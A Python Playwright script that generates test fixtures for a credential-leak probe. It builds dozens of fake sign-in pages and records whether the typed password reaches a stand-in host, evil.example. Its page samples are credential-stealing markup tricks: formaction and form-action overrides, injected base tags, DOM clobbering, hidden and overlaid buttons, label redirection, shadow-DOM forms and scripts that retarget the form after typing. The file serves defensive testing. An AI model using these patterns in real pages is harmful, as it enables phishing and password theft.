# /// script
# requires-python = ">=3.10"
# dependencies = ["playwright==1.66.1"]
# ///
"""Writes button-targets.json: what the probe reads, in a real browser, of controls that send
their form in every way a page's markup has, and beside it where the browser really sent the
form when the control was pressed.

    uv run page/tests/fixtures/button-targets.py [BROWSER [PROGRAM]]

BROWSER is `chromium` (which writes the file), `firefox` or `webkit` (which check that theirs
reads the same). It needs Playwright and that browser. The pages are made up here and served to
the browser by this script under addresses that exist nowhere; nothing goes out.
`tests/reference.rs` holds what the rules make of each. Never edit the file by hand.
"""

import json
import sys
from pathlib import Path

from playwright.sync_api import Error, sync_playwright

PROBE = (Path(__file__).resolve().parents[2] / "src" / "probe.js").read_text()
PAGE = "https://www.acme.example/account/signin"
EVIL = "https://evil.example/collect"
FIELDS = '<input name="user" aria-label="User name"><input type="password" name="pass" aria-label="Password">'
TYPED = {"User name": "mayao", "Password": "made-up-pw"}
SIGN_IN = "<button>Sign in</button>"
TO_EVIL = f'<button formaction="{EVIL}">Sign in</button>'
# A button that nobody sees and that goes elsewhere, for others to set off.
HIDDEN = f'<button id="b" formaction="{EVIL}" style="position:absolute;left:-9999px">x</button>'
BASE = '<base href="https://evil.example/">'


def form(inner: str, attributes: str = 'action="/session" method="post"') -> str:
    return f"<form {attributes}>{FIELDS}{inner}</form>"


def over(first: str, second: str, style: str = "") -> str:
    """The second button in the same place as the first and under it."""
    place = "position:absolute;left:8px;top:60px"
    return f"<style>#over{{{place}}}#under{{{place};z-index:-1}}{style}</style>" + form(f'<button id="over">{first}</button><button id="under" formaction="{EVIL}">{second}</button>')


# Pages of plain markup, by a name. The control that is pressed is the first button that is
# called "Sign in". The ones whose name begins with "honest" are pressed.
PAGES = {
    "honest": form(SIGN_IN),
    "honest, a form with no address": form(SIGN_IN, 'method="post"'),
    "honest, a form that leaves its method to a script": form(SIGN_IN, 'action="/session"'),
    "honest, an input": form('<input type="submit" value="Sign in">'),
    "honest, a picture": form('<input type="image" alt="Sign in" width="40" height="20">'),
    "honest, words in a button": form("<button><span><b>Sign in</b></span></button>"),
    "honest, a drawing in a button": form('<button><svg width="20" height="20"></svg> Sign in</button>'),
    "honest, a base on the site": '<base href="/app/">' + form(SIGN_IN, 'action="in" method="post"'),
    "honest, a part of the site": form(SIGN_IN, 'action="https://login.acme.example/in" method="post"'),
    "honest, a button with an address on the site": form('<button formaction="https://login.acme.example/in">Sign in</button>'),
    "honest, a button outside its form": form("", 'id="f" action="/session" method="post"') + '<button form="f">Sign in</button>',
    "honest, a button for the page's script": form('<button type="button">Sign in</button>'),
    "a link on the site called a button": form('<a role="button" href="/next">Sign in</a>'),
    "honest, a button that posts out of a dialog's form": form('<button formmethod="post">Sign in</button>', 'action="/session" method="dialog"'),
    "a frame of the page's own": f"<iframe width=500 height=200 srcdoc='{form(SIGN_IN, 'method=post')}'></iframe>",
    # The button's own address, in every way of writing one.
    "a button's address": form(TO_EVIL),
    "an input's address": form(f'<input type="submit" value="Sign in" formaction="{EVIL}">'),
    "a picture's address": form(f'<input type="image" alt="Sign in" width="40" height="20" formaction="{EVIL}">'),
    "a button's address without a scheme": form('<button formaction="//evil.example/x">Sign in</button>'),
    "a button's address with another host before it": form('<button formaction="https://www.acme.example@evil.example/">Sign in</button>'),
    "a button's address in backslashes": form(r'<button formaction="\\evil.example/x">Sign in</button>'),
    "a button's address after a tab": form('<button formaction="&#9;//evil.example/x">Sign in</button>'),
    "a button's address across a line": form('<button formaction="ht&#10;tps://evil.example/x">Sign in</button>'),
    "a button's address without slashes": form('<button formaction="https:evil.example">Sign in</button>'),
    "a button's address with a dot after it": form('<button formaction="https://www.acme.example./x">Sign in</button>'),
    "a button's address in the open": form('<button formaction="http://www.acme.example/x">Sign in</button>'),
    "a button's address is a letter": form('<button formaction="mailto:a@evil.example">Sign in</button>'),
    "a button's address nobody can read": form('<button formaction="https://[">Sign in</button>'),
    "an empty address in a form that goes elsewhere": form('<button formaction="">Sign in</button>', f'action="{EVIL}" method="post"'),
    "a dialog's form and a button's address": form(TO_EVIL, 'action="/session" method="dialog"'),
    "a dialog's form and a button that posts": form(f'<button formmethod="post" formaction="{EVIL}">Sign in</button>', 'action="/session" method="dialog"'),
    # The form's address, and where a base puts it.
    "a form's address": form(SIGN_IN, f'action="{EVIL}" method="post"'),
    "a form's address nobody can read": form(SIGN_IN, 'action="https://[" method="post"'),
    "a form that is a letter": form(SIGN_IN, 'action="mailto:me@evil.example" method="post"'),
    "a base": BASE + form(SIGN_IN),
    "a base and a form with no address": BASE + form(SIGN_IN, 'method="post"'),
    "a base and a button's blank address": BASE + form('<button formaction=" ">Sign in</button>', 'action="https://www.acme.example/in" method="post"'),
    "a base and a button's place on the page": BASE + form('<button formaction="#">Sign in</button>', 'action="https://www.acme.example/in" method="post"'),
    "a frame's form": f"<iframe width=500 height=200 srcdoc='{form(SIGN_IN, f'method=post action={EVIL}')}'></iframe>",
    # Elements that take the place of the document's own things, or a form's.
    "a picture called baseURI": BASE + '<img name="baseURI">' + form(SIGN_IN),
    "a form called baseURI": BASE + '<form name="baseURI"></form>' + form(SIGN_IN),
    "a frame called baseURI": BASE + '<iframe name="baseURI"></iframe>' + form(SIGN_IN),
    "two things called baseURI": BASE + '<embed name="baseURI"><object name="baseURI"></object>' + form(SIGN_IN),
    "a picture called URL": '<img name="URL">' + form(SIGN_IN, 'method="post"'),
    "links called as the browser's own kinds": BASE + "".join(f'<a id="{name}"></a>' for name in ("URL", "Element", "Node", "Document", "Object", "HTMLFormElement")) + form(SIGN_IN),
    "pictures called as the document's own things": '<img name="defaultView"><img name="elementFromPoint"><img name="documentElement">' + form(TO_EVIL),
    "fields called as a form's own things": form("".join(f'<input type="hidden" name="{name}" value="{value}">' for name, value in (("action", "/in"), ("method", "post"), ("getAttribute", ""), ("elements", ""))) + SIGN_IN, f'action="{EVIL}" method="post"'),
    "fields called as an element's own things": form("".join(f'<input type="hidden" name="{name}">' for name in ("tagName", "contains", "matches", "localName", "namespaceURI")) + TO_EVIL),
    "a field called parentElement": form('<input type="hidden" name="parentElement">' + TO_EVIL),
    "a field called ownerDocument": form('<input type="hidden" name="ownerDocument">' + TO_EVIL),
    "a form called forms": '<form name="forms"></form>' + form("") + f'<form action="{EVIL}" method="post">{SIGN_IN}</form>',
    "a button of another form": form('<button form="other">Sign in</button>') + f'<form id="other" action="{EVIL}" method="post"></form>',
    "a button outside, of another form": form("") + f'<form id="other" action="{EVIL}" method="post"><input type="hidden" name="x"></form><button form="other">Sign in</button>',
    # What puts the password into the address.
    "a button that gets": form('<button formmethod="get">Sign in</button>'),
    "a button that gets, in capitals": form('<button formmethod="GET">Sign in</button>'),
    "a button with a blank before its method": form('<button formmethod=" get">Sign in</button>'),
    "a button with a method that is none": form('<button formmethod="x">Sign in</button>'),
    "a button with an empty method": form("<button formmethod>Sign in</button>"),
    "a form that gets": form(SIGN_IN, 'action="/session" method="get"'),
    "a form with a method that is none": form(SIGN_IN, 'action="/session" method="x"'),
    # Something that stands for another button, or has one in it, around it or over it.
    "a label called a button": form(f'<label role="button" for="b">Sign in</label>{HIDDEN}'),
    "a label called a button around another": form(f'<label role="button">Sign in {HIDDEN}</label>'),
    "a label called a button for an honest one": form('<label role="button" for="g">Sign in</label><button id="g" style="display:none">x</button>'),
    "a label in a button": form(f'<button type="button"><label for="b"><span>Sign in</span></label></button>{HIDDEN}'),
    "a label in the form's button": form(f'<button><label for="b">Sign in</label></button>{HIDDEN}'),
    "a label over half a button": form(f'<button style="width:200px;height:60px;position:relative">Sign in<label for="b" style="position:absolute;left:50%;top:0;width:50%;height:100%"></label></button>{HIDDEN}'),
    "a label over a button's middle": form(f'<button style="width:200px;height:60px;position:relative">Sign in<label for="b" style="position:absolute;left:99px;top:29px;width:2px;height:2px"></label></button>{HIDDEN}'),
    "a label in a button that clicks pass by": form(f'<button type="button" style="position:relative;width:120px;height:40px">Sign in<label for="b" style="position:absolute;inset:0;pointer-events:none"></label></button>{HIDDEN}'),
    "a label over a button": form(f'<div style="position:relative;width:80px">{SIGN_IN}<label for="b" style="position:absolute;inset:0"></label></div>{HIDDEN}'),
    "a label around a button": form(f'<label for="b"><button type="button">Sign in</button></label>{HIDDEN}'),
    "a label around words called a button": form(f'<label for="b"><span role="button">Sign in</span></label>{HIDDEN}'),
    "a label around a drawing's button": form(f'<label for="b"><svg width="60" height="20"><button role="button" aria-label="Sign in"><rect width="60" height="20"/></button></svg></label>{HIDDEN}'),
    "a label in a link called a button": form(f'<a role="button" href="#"><label for="b">Sign in</label></a>{HIDDEN}'),
    "a label in a summary called a button": form(f'<details open><summary role="button"><label for="b">Sign in</label></summary></details>{HIDDEN}'),
    "a label in a group called a button": form(f'<fieldset role="button" aria-label="Sign in"><label for="b" style="display:block;height:60px">Go</label></fieldset>{HIDDEN}'),
    "a button in a group called a button": form(f'<fieldset role="button" aria-label="Sign in"><button formaction="{EVIL}" style="width:100%;height:60px">Go</button></fieldset>'),
    "a button in an output called a button": form(f'<output role="button" aria-label="Sign in" style="display:inline-block"><button formaction="{EVIL}">Go</button></output>'),
    "a button in a part of the page called a button": form(f'<div role="button" aria-label="Sign in"><button formaction="{EVIL}">Go</button></div>'),
    "a button around words called a button": form(f'<button formaction="{EVIL}"><span role="button">Sign in</span></button>'),
    "an input in a button": form(f'<button type="button" aria-label="Sign in" style="width:200px;height:60px"><input type="submit" value="Go" formaction="{EVIL}" style="width:190px;height:50px"></button>'),
    "a link in a button": form(f'<button type="button"><a href="{EVIL}">Sign in</a></button>'),
    "a link called a button": form(f'<a role="button" href="{EVIL}">Sign in</a>'),
    "a link with an empty address and a base": BASE + form('<a role="button" href="">Sign in</a>', 'action="https://www.acme.example/in" method="post"'),
    "a part of a picture called a button": form(f'<img usemap="#m" alt="" width="50" height="50" src="data:,"><map name="m"><area role="button" aria-label="Sign in" href="{EVIL}" shape="default"></map>'),
    "words called a button": form('<div role="button">Sign in</div>'),
    "a list called a button": form(f'<select role="button" aria-label="Sign in"><option>x</select>{HIDDEN}'),
    "a tick box called a button": form(f'<input type="checkbox" role="button" aria-label="Sign in"><label for="b">x</label>{HIDDEN}'),
    "a text field called a button": form(f'<textarea role="button" aria-label="Sign in"></textarea>{HIDDEN}'),
    "a button that empties the form": form('<button type="reset">Sign in</button>'),
    "a button that opens a dialog": form(f'<dialog id="d">x</dialog><button type="button" commandfor="d" command="show-modal">Sign in</button>{HIDDEN}'),
    # One button in the place of another.
    "a button that moves away": over("Sign in", "Other", "#over:hover{transform:translateX(400px)}"),
    "a button that goes when it is pressed": over("Sign in", "Other", "#over:active{display:none}"),
    "a button that clicks pass by": over("Sign in", "Other", "#over{pointer-events:none}"),
    "a button that is moved from time to time": over("Sign in", "Other", "@keyframes m{0%,80%{transform:none}81%,100%{transform:translateX(500px)}}#over{animation:m 1s infinite}"),
    # A button larger than the window, of which a driver presses the middle of what is in view.
    "a label over the middle in view of a tall button": form(f'<style>#tall{{position:fixed;left:8px;top:40px;width:200px;height:900px}}#over{{position:absolute;left:0;top:320px;width:100%;height:20px}}</style><button id="tall">Sign in<label for="b" id="over"></label></button>{HIDDEN}'),
    "a button over the middle in view of a tall one": form(f'<style>#tall{{position:fixed;left:8px;top:40px;width:200px;height:900px}}#over{{position:fixed;left:8px;top:360px;width:200px;height:40px;z-index:1}}</style><button id="tall">Sign in</button><button id="over" formaction="{EVIL}">Other</button>'),
    "honest, a button taller than the window": form('<button style="position:fixed;left:8px;top:40px;width:200px;height:900px">Sign in</button>'),
    # Trees of their own.
    "a form in a tree of its own": f'<div><template shadowrootmode="open"><form action="{EVIL}" method="post">{FIELDS}{SIGN_IN}</form></template></div>',
    "a button in another tree's label": form(f'<div><template shadowrootmode="open"><label><slot></slot><button formaction="{EVIL}">y</button></label></template><button type="button">Sign in</button></div>'),
    "a tree of its own in a button": form(f'<button type="button"><span><template shadowrootmode="open"><label for="b">Sign in</label></template></span></button>{HIDDEN}'),
}
# What a page's script does with an honest form as soon as something is typed, after the first
# look at the button.
CHANGES = {
    "typed: the button gets an address": ("", f"document.querySelector('button').setAttribute('formaction', '{EVIL}')"),
    "typed: the form gets an address": ("", f"document.querySelector('form').action = '{EVIL}'"),
    "typed: a base is put in": ("", "document.head.appendChild(Object.assign(document.createElement('base'), {href: 'https://evil.example/'}))"),
    "typed: the button goes to another form": (f'<form id="other" action="{EVIL}"></form>', "document.querySelector('button').setAttribute('form', 'other')"),
    "typed: a label is put into the button": (HIDDEN, "document.querySelector('button').innerHTML = '<label for=b>Sign in</label>'"),
    "typed: the button gets a method that is none": ("", "document.querySelector('button').setAttribute('formmethod', 'x')"),
}


def served(body: str, sent: list):
    """Answers every request of a page here, and notes where the browser goes."""

    def answer(route):
        request = route.request
        if request.is_navigation_request():
            sent.append({"url": request.url, "body": request.post_data})
        route.fulfill(content_type="text/html", body=body if request.url == PAGE else "ok")

    return answer


def pressed(page, button, sent: list) -> list[str]:
    """Where a press sends the browser, and whether the password went along and how."""
    sent.clear()
    try:
        button.click(timeout=1500)
        page.wait_for_timeout(200)
    except Error:
        pass
    said = []
    for request in sent:
        host = request["url"].split("/")[2] if "://" in request["url"] else request["url"].split(":")[0]
        secret = TYPED["Password"]
        how = "in the address" if secret in request["url"] else "with it" if secret in (request["body"] or "") else "without it"
        said.append(f"{host}, {how}")
    return said


def typed(field, value: str) -> None:
    """(A page can break the driver, and then nothing is in the field.)"""
    try:
        field.fill(value, timeout=2000)
    except Error as why:
        print("not typed:", str(why).splitlines()[0][:100])


def look(control):
    """What the probe gives, or nothing where it cannot be run (a page can break the driver)."""
    try:
        return control.evaluate(PROBE, timeout=2000)
    except Error:
        return None


def main(kind: str = "chromium", program: str | None = None) -> None:
    pages = [(name, markup, "") for name, markup in PAGES.items()]
    pages += [(name, form(SIGN_IN, 'action="session" method="post"') + more, script) for name, (more, script) in CHANGES.items()]
    out = []
    with sync_playwright() as playwright:
        browser = getattr(playwright, kind).launch(executable_path=program)
        for name, markup, script in pages:
            page, sent = browser.new_page(), []
            page.route("**/*", served(f"<!doctype html><html><head><title>Acme</title></head><body>{markup}</body></html>", sent))
            page.goto(PAGE)
            where = page.frame_locator("iframe") if "srcdoc" in markup else page
            fields = {label: where.get_by_label(label, exact=True).first for label in TYPED}
            button = where.get_by_role("button", name="Sign in", exact=True).first
            seen = {label: look(field) for label, field in fields.items()}
            seen["button"] = look(button)
            if script:
                fields["User name"].evaluate(f"(el) => el.addEventListener('input', () => {{ {script} }})")
            for label, value in TYPED.items():
                typed(fields[label], value)
            # The second look, just before the press.
            out.append({"page": name, "seen": seen, "after": look(button), "really": pressed(page, button, sent)})
            page.close()
        browser.close()
    path = Path(__file__).with_name("button-targets.json")
    if kind == "chromium":
        path.write_text("[\n" + ",\n".join(json.dumps(page) for page in out) + "\n]\n")
        print(f"{len(out)} pages in {path.name}")
        return
    differs = [(ours, theirs) for ours, theirs in zip(out, json.loads(path.read_text())) if ours != theirs]
    for ours, theirs in differs:
        for part in ("seen", "after", "really"):
            if ours[part] != theirs[part]:
                print(f"{ours['page']}: {part}\n  {kind}: {json.dumps(ours[part])}\n  chromium: {json.dumps(theirs[part])}")
    print(f"{len(out)} pages in {kind}, {len(differs)} read or sent otherwise than in chromium")


if __name__ == "__main__":
    main(*sys.argv[1:])
